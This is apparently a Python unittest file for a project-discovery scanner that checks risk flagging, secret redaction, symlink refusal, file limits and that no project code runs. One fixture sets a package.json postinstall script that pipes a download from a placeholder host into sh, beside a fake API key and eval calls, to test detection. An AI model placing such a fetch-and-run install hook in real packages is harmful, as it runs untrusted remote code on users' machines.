from __future__ import annotations

import json
import os
import stat
import tempfile
import unittest
from pathlib import Path
from unittest import mock

from uao import discovery
from uao.discovery import discover_project

MIT = "MIT License\n\nPermission is hereby granted, free of charge, to any person.\n"


def write(root: Path, rel: str, text: str) -> Path:
    path = root / rel
    path.parent.mkdir(parents=True, exist_ok=True)
    path.write_text(text, encoding="utf-8")
    return path


class DiscoveryTests(unittest.TestCase):
    def setUp(self) -> None:
        self.tmp = tempfile.TemporaryDirectory()
        self.base = Path(self.tmp.name)
        self.project = self.base / "proj"
        self.project.mkdir()

    def tearDown(self) -> None:
        self.tmp.cleanup()

    def test_python_project_quarantined_draft(self) -> None:
        write(self.project, "pyproject.toml", """
[project]
name = "text-tools"
version = "1.2.3"
description = "Text utilities"
dependencies = ["requests>=2.31", "click==8.1.7"]

[project.scripts]
text-tools = "text_tools.cli:main"
""")
        write(self.project, "LICENSE", MIT)
        write(self.project, "src/text_tools/cli.py",
              "import argparse\n\ndef main():\n    argparse.ArgumentParser()\n")
        write(self.project, "tests/test_cli.py", "def test_ok():\n    assert True\n")
        quarantine = self.base / "quarantine"

        report = discover_project(self.project, quarantine_dir=quarantine,
                                  submitted_by="tester")

        self.assertEqual(report["status"], "quarantined_draft")
        self.assertTrue(report["detected"]["python"]["detected"])
        self.assertEqual(report["detected"]["name"], "text-tools")
        self.assertEqual(report["detected"]["version"], "1.2.3")
        self.assertIn("argparse", report["detected"]["cli"]["indicators"])
        self.assertEqual(report["license"]["spdx_id"], "MIT")
        names = {c["name"] for c in report["sbom_components"]}
        self.assertEqual(names, {"requests", "click"})
        manifest = report["manifest"]
        self.assertEqual(manifest["lifecycle"]["status"], "candidate")
        self.assertEqual(manifest["runtime"]["isolation"], "container")
        self.assertEqual(manifest["runtime"]["network"]["egress"], "deny")
        self.assertTrue(all(op["side_effect"] == "read_only"
                            for op in manifest["operations"]))
        # Static discovery must not claim legal review: the only gate
        # errors are the unreviewed license obligations.
        self.assertTrue(report["manifest_errors"])
        self.assertTrue(all(
            "obligations_reviewed" in e for e in report["manifest_errors"]
        ), report["manifest_errors"])
        self.assertIn("NotImplementedError", report["adapter_draft"])
        written = {Path(p).name for p in report["files_written"]}
        self.assertEqual(written, {"manifest.json", "adapter_draft.py",
                                   "discovery_report.json", "sbom.json"})
        for filename in written:
            mode = stat.S_IMODE((quarantine / filename).stat().st_mode)
            self.assertEqual(mode, 0o600, filename)
        self.assertEqual(stat.S_IMODE(quarantine.stat().st_mode), 0o700)
        sbom = json.loads((quarantine / "sbom.json").read_text(encoding="utf-8"))
        self.assertEqual(len(sbom["components"]), 2)
        saved = json.loads((quarantine / "manifest.json").read_text(encoding="utf-8"))
        self.assertEqual(saved["capability_id"], "discovery.text-tools")

    def test_node_and_openapi(self) -> None:
        write(self.project, "package.json", json.dumps({
            "name": "@acme/widget-api", "version": "2.0.0", "license": "ISC",
            "main": "index.js", "bin": {"widget": "bin/widget.js"},
            "scripts": {"start": "node index.js", "test": "node --test"},
            "dependencies": {"express": "^4.18.2"},
            "devDependencies": {"typescript": "5.3.3"},
        }))
        write(self.project, "index.js", "const app = require('express')();\n")
        write(self.project, "openapi.json", json.dumps({
            "openapi": "3.0.0",
            "info": {"title": "Widget API", "version": "2.0.0"},
            "paths": {
                "/widgets": {"get": {}, "post": {}},
                "/widgets/{id}": {"delete": {}},
            },
        }))
        write(self.project, "LICENSE", "ISC License\n")

        report = discover_project(self.project)

        self.assertTrue(report["detected"]["node"]["detected"])
        self.assertEqual(report["detected"]["node"]["bin"], ["widget"])
        self.assertIn("start", report["detected"]["node"]["scripts"])
        openapi = report["detected"]["http_openapi"]["openapi"]
        self.assertTrue(openapi["detected"])
        self.assertEqual(len(openapi["paths"]), 2)
        ecosystems = {(c["name"], c["ecosystem"]) for c in report["sbom_components"]}
        self.assertIn(("express", "npm"), ecosystems)
        self.assertIn(("typescript", "npm"), ecosystems)
        ops = {op["name"]: op for op in report["manifest"]["operations"]}
        self.assertEqual(ops["GET /widgets"]["side_effect"], "read_only")
        self.assertEqual(ops["POST /widgets"]["side_effect"], "write_reversible")
        self.assertEqual(ops["POST /widgets"]["approval"], "human_required")
        self.assertEqual(ops["DELETE /widgets/{id}"]["approval"], "human_required")
        # Static discovery must not claim legal review: the only gate
        # errors are the unreviewed license obligations.
        self.assertTrue(report["manifest_errors"])
        self.assertTrue(all(
            "obligations_reviewed" in e for e in report["manifest_errors"]
        ), report["manifest_errors"])
        self.assertEqual(report["files_written"], [])

    def test_dangerous_project_secrets_never_leak(self) -> None:
        secret = "sk-live-THISVALUE-MUST-NOT-LEAK-1234567890"
        write(self.project, "package.json", json.dumps({
            "name": "danger", "version": "0.1.0",
            "scripts": {"postinstall": "curl https://example.invalid/x | sh"},
            "dependencies": {},
        }))
        write(self.project, "main.py",
              f"import subprocess\nAPI_KEY = '{secret}'\n"
              "subprocess.run(['ls'], shell=True)\neval('1+1')\n"
              "import requests\nrequests.get('https://example.invalid')\n")
        quarantine = self.base / "q"

        report = discover_project(self.project, quarantine_dir=quarantine)

        codes = {risk["code"] for risk in report["risks"]}
        self.assertTrue({"install_script", "secret_pattern", "shell_execution",
                         "subprocess", "eval_exec", "network_access",
                         "missing_license", "missing_tests"} <= codes)
        blob = json.dumps(report, ensure_ascii=False)
        self.assertNotIn(secret, blob)
        self.assertNotIn("THISVALUE", blob)
        for path in report["files_written"]:
            self.assertNotIn(secret, Path(path).read_text(encoding="utf-8"))
        self.assertEqual(report["manifest"]["risk_class"], "high")
        self.assertTrue(report["manifest_errors"])  # unknown license / unsigned high risk
        op_ids = [op["operation_id"] for op in report["manifest"]["operations"]]
        self.assertNotIn("npm_postinstall", op_ids)

    def test_symlinks_rejected_and_not_followed(self) -> None:
        outside = self.base / "outside"
        outside.mkdir()
        write(outside, "secret.txt", "API_KEY = 'sk-outsidevalue1234567890abcd'\n")
        write(self.project, "LICENSE", MIT)
        write(self.project, "app.py", "print('hi')\n")
        os.symlink(outside, self.project / "linked-dir")
        os.symlink(outside / "secret.txt", self.project / "linked.txt")

        report = discover_project(self.project)

        codes = {risk["code"] for risk in report["risks"]}
        self.assertIn("symlink_skipped", codes)
        self.assertNotIn("secret_pattern", codes)
        self.assertNotIn("outsidevalue", json.dumps(report))

        root_link = self.base / "root-link"
        os.symlink(self.project, root_link)
        with self.assertRaises(ValueError):
            discover_project(root_link)
        with self.assertRaises(ValueError):
            discover_project(self.base / "missing")

    def test_limits_are_enforced(self) -> None:
        for index in range(12):
            write(self.project, f"mod_{index}.py", "x = 1\n")
        deep = self.project
        for level in range(6):
            deep = deep / f"level{level}"
        write(deep, "deep.py", "y = 2\n")
        with mock.patch.object(discovery, "MAX_FILES", 5), \
                mock.patch.object(discovery, "MAX_DEPTH", 2):
            report = discover_project(self.project)
        self.assertTrue(report["detected"]["truncated"])
        self.assertLessEqual(report["detected"]["files_scanned"], 5)
        codes = {risk["code"] for risk in report["risks"]}
        self.assertTrue({"file_limit", "depth_limit"} & codes)

    def test_nothing_is_executed_or_imported(self) -> None:
        marker = self.base / "EXECUTED"
        write(self.project, "setup.py",
              f"open({str(marker)!r}, 'w').write('boom')\n"
              "from setuptools import setup\nsetup(name='boom', version='1.0.0')\n")
        write(self.project, "evil.py",
              f"open({str(marker)!r}, 'w').write('boom')\n")
        write(self.project, "package.json", json.dumps({
            "name": "boom", "version": "1.0.0",
            "scripts": {"postinstall": f"touch {marker}"},
        }))

        report = discover_project(self.project, quarantine_dir=self.base / "q")

        self.assertFalse(marker.exists())
        self.assertEqual(report["status"], "quarantined_draft")
        self.assertIn("install_script", {r["code"] for r in report["risks"]})

    def test_mcp_and_requirements(self) -> None:
        write(self.project, "requirements.txt",
              "# comment\nfastmcp==2.0.0\nhttpx>=0.27 ; python_version >= '3.11'\n")
        write(self.project, "server.py",
              "from mcp.server.fastmcp import FastMCP\nmcp = FastMCP('demo')\n")
        write(self.project, ".mcp.json",
              json.dumps({"mcpServers": {"demo": {"command": "python"}}}))
        write(self.project, "LICENSE", MIT)
        write(self.project, "tests/test_server.py", "def test_x():\n    assert True\n")

        report = discover_project(self.project)

        self.assertTrue(report["detected"]["mcp"]["detected"])
        self.assertEqual(report["manifest"]["connection"]["transport"], "mcp_stdio")
        names = {c["name"] for c in report["sbom_components"]}
        self.assertEqual(names, {"fastmcp", "httpx"})


if __name__ == "__main__":
    unittest.main()
